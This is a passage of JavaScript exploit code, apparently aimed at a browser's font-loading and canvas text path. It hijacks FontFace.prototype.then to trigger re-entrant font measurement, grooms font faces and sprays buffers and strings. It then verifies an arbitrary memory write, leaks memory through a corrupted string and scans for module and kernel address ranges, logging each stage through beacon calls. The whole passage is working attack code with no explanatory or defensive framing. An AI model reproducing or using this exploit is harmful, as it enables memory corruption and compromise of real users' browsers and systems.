                            ) >>> 0;
                            var wv = whi * 4294967296 + wlo;
                            var wtag = null;
                            if (wv >= kModVal && wv < kModEnd) wtag = 'M+0x' + (wv - kModVal).toString(16);
                            else if (wv >= kLkVal && wv < kLkVal + 0x200000) wtag = 'K+0x' + (wv - kLkVal).toString(16);
                            else if (wv >= 0x1000000000 && wv < 0x1004000000) wtag = 'H';
                            if (wtag) {
                              kwTotal++;
                              if (kwHits.length < 40) kwHits.push('0x' + (0x7f000 + wso).toString(16) + '=' + wtag);
                            }
                          }
                          sb('KRECON_WSTACK', 'hits=' + kwTotal + '|' + kwHits.join(',').slice(0, 1500));
                        }
                      } catch (eT) {
                        sb(
                          'KRECON_WERR',
                          'msg=' + encodeURIComponent(String((eT && eT.message) || eT).slice(0, 100)),
                        );
                      }
                    }, 1200);
                  }
                }
              }
            }
          }
        }
      } catch (eKr) {
        sb(
          'KRECON_ERR',
          'msg=' + encodeURIComponent(String((eKr && eKr.message) || eKr).slice(0, 110)),
        );
      }
    } catch (e2) {
      sb('FONTSEG_SREAD2', 'err=' + encodeURIComponent(e2.name) + '|msg=' + encodeURIComponent(String(e2.message || '').slice(0, 120)));
    }
    return;
  }
  var hits = 0;
  var reentered = false;
  var reentries = 0;
  var armed = false;

  function runNested(family, mode, thisStage) {
    var localSprayed = 0;
    for (var sizeIndex = 0; sizeIndex < 40; sizeIndex++) {
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=canvas|stage=' + thisStage);
      var c = document.createElement('canvas');
      c.width = 10;
      c.height = 10;
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=ctx|stage=' + thisStage);
      var context = c.getContext('2d');
      if (!context) break;
      var fontText = 110 + sizeIndex * 10 + '% ' + family;
      if (sizeIndex === 0)
        sb('FONTSEG_STEP', 'i=0|s=setfont|font=' + encodeURIComponent(fontText) + '|stage=' + thisStage);
      context.font = fontText;
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=setfont_done|stage=' + thisStage);
      if (sizeIndex === 0) sb('FONTSEG_STEP', 'i=0|s=measure|stage=' + thisStage);
      var width = context.measureText('a').width;
      if (sizeIndex === 0)
        sb('FONTSEG_STEP', 'i=0|s=measure_done|w=' + width + '|stage=' + thisStage);
      reentries++;
      if (
        sprayCount > 0 &&
        sizeIndex === sprayAt &&
        (mode === 'zero' || mode === 'fake' || mode === 'strings')
      ) {
        if (mode === 'fake') {
          stage2Buffers = allocateSpray(sprayCount, stage2TargetLo, stage2TargetHi, true);
        } else if (mode === 'strings') {
          stage1Strings = allocateStringSpray(sprayCount);
        } else {
          stage1Buffers = allocateSpray(sprayCount, 0, 0, false);
        }
        localSprayed = sprayCount;
        sprayed = sprayCount;
        break;
      }
      sb('FONTSEG_ITER_DONE', 'i=' + sizeIndex + '|w=' + width + '|reentries=' + reentries + '|stage=' + thisStage);
      if ((sizeIndex % 10) === 9) {
        b('FONTSEG_PROGRESS', 'reentries=' + reentries + '|groom=' + groomCount + '|stage=' + thisStage);
      }
    }
    return localSprayed;
  }

  try {
    var face = new FontFace('MyTestFam', 'local(Arial)');
    face.loaded;
    document.fonts.add(face);
    sb('FONTSEG_ARMED', 'face_status=' + encodeURIComponent(face.status) + '|groom=' + groomCount);

    if (groomCount > 0) {
      var styles = ['normal', 'italic'];
      var stretches = [
        'ultra-condensed',
        'extra-condensed',
        'condensed',
        'semi-condensed',
        'normal',
        'semi-expanded',
        'expanded',
        'extra-expanded',
        'ultra-expanded',
      ];
      var weights = ['100', '200', '300', '400', '500', '600', '700', '800', '900'];
      var made = 0;
      var valid = 0;
      var bad = 0;
      var lastShorthand = '';
      for (var si = 0; si < styles.length && made < groomCount; si++) {
        for (var sti = 0; sti < stretches.length && made < groomCount; sti++) {
          for (var wi = 0; wi < weights.length && made < groomCount; wi++) {
            var shorthand =
              styles[si] + ' ' + stretches[sti] + ' ' + weights[wi] + ' 10px MyTestFam';
            lastShorthand = shorthand;
            made++;
            try {
              document.fonts.check(shorthand, 'a');
              valid++;
            } catch (groomError) {
              bad++;
            }
          }
        }
      }
      sb(
        'FONTSEG_GROOM',
        'asked=' +
          groomCount +
          '|made=' +
          made +
          '|valid=' +
          valid +
          '|bad=' +
          bad +
          '|last=' +
          encodeURIComponent(lastShorthand),
      );
    }

    Object.defineProperty(FontFace.prototype, 'then', {
      configurable: true,
      get: function () {
        if (!armed) return undefined;
        if (reentered) {
          hits++;
          b('FONTSEG_NESTED_THEN', 'hits=' + hits);
          return undefined;
        }
        reentered = true;
        hits++;
        var thisStage = stage;
        sb(
          'FONTSEG_THEN',
          'hits=' +
            hits +
            '|armed=' +
            (armed ? 1 : 0) +
            '|reentered=0|variant=' +
            variant +
            '|stage=' +
            thisStage +
            '|groom=' +
            groomCount,
        );
        try {
          if (variant === 'same') {
            b('FONTSEG_SAME', 'start');
            var c0 = document.createElement('canvas');
            c0.width = 10;
            c0.height = 10;
            var ctx0 = c0.getContext('2d');
            ctx0.font = '10px MyTestFam';
            var w0 = ctx0.measureText('a').width;
            sb('FONTSEG_SAME', 'done|w=' + w0 + '|hits=' + hits);
            reentered = false;
            return undefined;
          }
          sb(
            'FONTSEG_NEST_START',
            'variant=' +
              variant +
              '|stage=' +
              thisStage +
              '|groom=' +
              groomCount,
          );
          var gotSpray = 0;
          if ((variant === 'awtest' || variant === 'sread') && thisStage === 2) {
            gotSpray = runNested('MyTestFam2', 'fake', 2);
          } else if (variant === 'sread' && thisStage === 1) {
            gotSpray = runNested('MyTestFam', 'strings', 1);
          } else {
            gotSpray = runNested('MyTestFam', 'zero', thisStage);
          }
          if (!gotSpray)
            sb(
              'FONTSEG_REENTERED',
              'reentries=' +
                reentries +
                '|hits=' +
                hits +
                '|groom=' +
                groomCount +
                '|stage=' +
                thisStage,
            );
        } catch (error) {
          sb(
            'FONTSEG_REENTER_ERR',
            'stage=' +
              thisStage +
              '|name=' +
              encodeURIComponent(error.name) +
              '|msg=' +
              encodeURIComponent(String(error.message || '').slice(0, 120)),
          );
        }
        reentered = false;
        if (!sprayed) sb('FONTSEG_RETURN', 'ok|reentries=' + reentries + '|groom=' + groomCount);
        return undefined;
      },
    });

    var canvas = document.createElement('canvas');
    canvas.width = 10;
    canvas.height = 10;
    var ctx = canvas.getContext('2d');
    stage = 1;
    armed = true;
    ctx.font = '100% MyTestFam';
    sb('FONTSEG_OUTER_SET', 'font=100%|hits=' + hits + '|groom=' + groomCount + '|stage=1');
    var width = ctx.measureText('a').width;
    armed = false;
    var scanHits = -1;
    var stage1Result = null;
    if (sprayed > 0) {
      if (variant === 'sread') {
        stage1Result = scanStrings(stage1Strings, 'FONTSEG_SSCAN', true);
      } else {
        stage1Result = scanBuffers(stage1Buffers, 'FONTSEG_SCAN', true);
      }
      scanHits = stage1Result.hits;
    }
    sb(
      'FONTSEG_AFTER',
      'width=' +
        width +
        '|hits=' +
        hits +
        '|reentries=' +
        reentries +
        '|groom=' +
        groomCount +
        '|sprayed=' +
        sprayed +
        '|scanHits=' +
        scanHits,
    );

    if (variant === 'awtest') {
      if (!stage1Result || stage1Result.index < 0) {
        sb(
          'FONTSEG_AWTEST',
          'stage1=miss|bufs=' + (stage1Buffers ? stage1Buffers.length : 0) + '|scanHits=' + scanHits,
        );
      } else {
        var target = addWords(stage1Result.baseLo, stage1Result.baseHi, WRITE_OFFSET);
        stage2TargetLo = target[0];
        stage2TargetHi = target[1];
        sb(
          'FONTSEG_AW_PREP',
          'idx=' +
            stage1Result.index +
            '|bucket=' +
            stage1Result.bucket +
            '|base_lo=' +
            hex32(stage1Result.baseLo) +
            '|base_hi=' +
            hex32(stage1Result.baseHi) +
            '|target_lo=' +
            hex32(stage2TargetLo) +
            '|target_hi=' +
            hex32(stage2TargetHi) +
            '|off=' +
            WRITE_OFFSET,
        );
        var face2 = new FontFace('MyTestFam2', 'local(Arial)', { unicodeRange: 'U+0041-005A' });
        face2.loaded;
        document.fonts.add(face2);
        sb(
          'FONTSEG_AW_ARMED',
          'status=' +
            encodeURIComponent(face2.status) +
            '|range=' +
            encodeURIComponent(face2.unicodeRange) +
            '|stage=2',
        );
        stage = 2;
        var canvas2 = document.createElement('canvas');
        canvas2.width = 10;
        canvas2.height = 10;
        var ctx2 = canvas2.getContext('2d');
        armed = true;
        ctx2.font = '100% MyTestFam2';
        sb('FONTSEG_AW_OUTER_SET', 'font=100%25%20MyTestFam2|hits=' + hits + '|stage=2');
        var width2 = ctx2.measureText('A').width;
        armed = false;
        sb(
          'FONTSEG_AW_AFTER',
          'w=' +
            width2 +
            '|hits=' +
            hits +
            '|reentries=' +
            reentries +
            '|stage=2|sprayed2=' +
            (stage2Buffers ? stage2Buffers.length : 0),
        );
        if (stage2Buffers) {
          var u1 = new Uint32Array(stage1Buffers[stage1Result.index]);
          var wo = WRITE_OFFSET >>> 2;
          var w0 = u1[wo];
          var w1 = u1[wo + 1];
          var w2 = u1[wo + 2];
          var w3 = u1[wo + 3];
          var ok = w0 === 0x41 && w1 === 0x5a && (w2 !== 0 || w3 !== 0);
          sb(
            'FONTSEG_AWVERIFY',
            'ok=' +
              (ok ? 1 : 0) +
              '|from=' +
              hex32(w0) +
              '|to=' +
              hex32(w1) +
              '|acc_lo=' +
              hex32(w2) +
              '|acc_hi=' +
              hex32(w3) +
              '|target_lo=' +
              hex32(stage2TargetLo) +
              '|target_hi=' +
              hex32(stage2TargetHi),
          );
        } else {
          sb('FONTSEG_AWVERIFY', 'ok=0|reason=nospray');
        }
      }
    }

    if (variant === 'sread') {
      if (!stage1Result || stage1Result.index < 0) {
        sb(
          'FONTSEG_SREAD',
          'stage1=miss|strings=' + (stage1Strings ? stage1Strings.length : 0) + '|scanHits=' + scanHits,
        );
      } else {
        stage2TargetLo = stage1Result.selfLo;
        stage2TargetHi = stage1Result.selfHi;
        sb(
          'FONTSEG_SREAD_PREP',
          'idx=' +
            stage1Result.index +
            '|bucket=' +
            stage1Result.bucket +
            '|off=' +
            stage1Result.off +
            '|self_lo=' +
            hex32(stage1Result.selfLo) +
            '|self_hi=' +
            hex32(stage1Result.selfHi) +
            '|target_lo=' +
            hex32(stage2TargetLo) +
            '|target_hi=' +
            hex32(stage2TargetHi) +
            '|acc_lo=' +
            hex32(stage1Result.accLo) +
            '|acc_hi=' +
            hex32(stage1Result.accHi),
        );
        var sface = new FontFace('MyTestFam2', 'local(Arial)', { unicodeRange: 'U+8000-40000' });
        sface.loaded;
        document.fonts.add(sface);
        sb(
          'FONTSEG_SREAD_ARMED',
          'status=' +
            encodeURIComponent(sface.status) +
            '|range=' +
            encodeURIComponent(sface.unicodeRange) +
            '|stage=2',
        );
        stage = 2;
        var scanvas = document.createElement('canvas');
        scanvas.width = 10;
        scanvas.height = 10;
        var sctx = scanvas.getContext('2d');
        armed = true;
        sctx.font = '100% MyTestFam2';
        sb('FONTSEG_SREAD_OUTER_SET', 'font=100%25%20MyTestFam2|hits=' + hits + '|stage=2');
        var swidth = sctx.measureText('A').width;
        armed = false;
        sb(
          'FONTSEG_SREAD_AFTER',
          'w=' +
            swidth +
            '|hits=' +
            hits +
            '|reentries=' +
            reentries +
            '|stage=2|sprayed2=' +
            (stage2Buffers ? stage2Buffers.length : 0),
        );
        var writeIndex = -1;
        var writeBucket = -1;
        if (stage2Buffers) {
          for (var wi2 = 0; wi2 < stage2Buffers.length && writeIndex < 0; wi2++) {
            var uw = new Uint32Array(stage2Buffers[wi2]);
            for (var bi2 = 0; bi2 < VALUE_OFFSETS.length; bi2++) {
              var wo2 = VALUE_OFFSETS[bi2] >>> 2;
              if (
                uw[wo2] === stage2TargetLo &&
                uw[wo2 + 1] === stage2TargetHi &&
                uw[wo2 + 2] === 1 &&
                uw[wo2 + 3] === 1
              ) {
                writeIndex = wi2;
                writeBucket = bi2;
                break;
              }
            }
          }
        }
        var hitStr = stage1Strings[stage1Result.index];
        var readLen = 0;
        try {
          readLen = hitStr.length;
        } catch (lenError) {
          readLen = -1;
        }
        sb(
          'FONTSEG_SREAD_META',
          'idx=' +
            stage1Result.index +
            '|bucket=' +
            stage1Result.bucket +
            '|off=' +
            stage1Result.off +
            '|self_lo=' +
            hex32(stage1Result.selfLo) +
            '|self_hi=' +
            hex32(stage1Result.selfHi) +
            '|acc_lo=' +
            hex32(stage1Result.accLo) +
            '|acc_hi=' +
            hex32(stage1Result.accHi) +
            '|len=' +
            readLen +
            '|w2idx=' +
            writeIndex +
            '|w2bucket=' +
            writeBucket,
        );
        if (readLen === 0x40000) {
          for (var chunk = 0; chunk < 3; chunk++) {
            var out = [];
            var missing = false;
            for (var w = 0; w < 32; w++) {
              var base = (chunk * 32 + w) * 4;
              var c0 = hitStr.charCodeAt(base);
              var c1 = hitStr.charCodeAt(base + 1);
              var c2 = hitStr.charCodeAt(base + 2);
              var c3 = hitStr.charCodeAt(base + 3);
              if (c0 !== c0 || c1 !== c1 || c2 !== c2 || c3 !== c3) {
                missing = true;
                break;
              }
              out.push(
                hex32(((c0 & 255) | ((c1 & 255) << 8) | ((c2 & 255) << 16) | ((c3 & 255) << 24)) >>> 0),
              );
            }
            sb('FONTSEG_ACC' + chunk, missing ? 'NaN' : out.join(''));
          }
        } else {
          sb('FONTSEG_ACC0', 'len_mismatch|len=' + readLen);
        }
      }
    }
  } catch (outer) {
    sb(
      'FONTSEG_ERR',
      'name=' +
        encodeURIComponent(outer.name) +
        '|msg=' +
        encodeURIComponent(String(outer.message || '').slice(0, 120)),
    );
  }
})();
